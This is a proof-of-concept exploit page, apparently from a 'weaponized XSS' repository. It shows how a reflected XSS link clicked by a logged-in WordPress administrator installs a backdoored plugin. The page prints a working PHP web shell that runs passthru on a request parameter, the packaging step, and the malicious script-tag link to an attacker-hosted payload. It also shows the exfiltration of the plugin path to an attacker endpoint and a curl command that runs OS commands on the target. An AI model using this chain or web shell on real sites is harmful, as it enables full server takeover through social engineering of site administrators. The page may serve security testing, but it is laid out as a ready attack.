# [AUTHN] Install Plugin (RCE)

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

## Exploitation Steps
1. [create backdoored CMS module] backdoor source code

    * **NOTE**: update/customize PHP backdoor in `WP_PoC.php`

    (`WP_PoC.php`)

    ```
    <?php
    /**
     * Plugin Name: WP RCE PoC - Install Plugin
     * Version: 1.0.0
     * Author: WP Admin
     * Author URI: https://localhost
     * License: GPL2
     */
    if (md5($_GET['pass']) === '098f6bcd4621d373cade4e832627b4f6') { echo passthru($_GET['cmd']); }
    ?>
    ```

2. [create backdoored CMS module] create WordPress plugin

    ```
    zip WP_PoC.zip WP_PoC.php
    ```

3. [setup exploit] change payload variable values (`installPluginWP.js`)

    `pluginUri` - URI of WordPress plugin (containing backdoor), to be installed on target site

    `exfilUri` - URI of attacker-controlled endpoint for plugin name exfiltration (**NOTE**: plugin directory name randomized during plugin install)

    `wordpressUriPathWebRootwpRoot` - path to WordPress installation on the target system, with trailing backslash (e.g. `"/wordpress/"`)

4. [setup exploit] setup web server (to serve the payload/plugin)

5. [social engineering attack] victim user (with administrative privileges) logs in

    http://192.168.5.10/wp-login.php

6. [social engineering attack] victim user clicks link

    ```
    http://192.168.5.10/rxss.php?q=<script src=http://192.168.5.5/installPluginWP.js></script>
    ```

    * **NOTES**:
      * `192.168.5.10` - target WordPress site
      * `192.168.5.5` - web server hosting the payload

7. [post exploit] attacker receives exfiltrated plugin directory name

    ```
    [*] ... - - [...] "GET /exfil?WP_PoC-6-rykIKZQhw1XmehwB%2FWP_PoC.php HTTP/1.1" 200 0
    ```

8. [post exploit] execute OS command

    ```
    curl -s "http://192.168.5.10/wp-content/plugins/WP_PoC-6-rykIKZQhw1XmehwB/WP_PoC.php?pass=test&cmd=id" | head -n 1
    ```

    * **NOTE**: module URL constructed based on name of installed module

8. [uninstall module] uninstall module via GUI

    *WordPress ➔ Plugins ➔ Installed Plugins ➔ [WP RCE PoC - Install Plugin] Delete ➔ OK*

## Screenshot

* **NOTE**: the screenshot covers steps 1 to 8 from the "Exploitation Steps" section

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/03_WordPress/03_installPlugin/01_screenshots/WordPress_-_install_plugin_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/03_WordPress/03_installPlugin/01_screenshots/WordPress_-_install_plugin_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/e2a5fa16-2636-43f0-9761-f1c22b479263
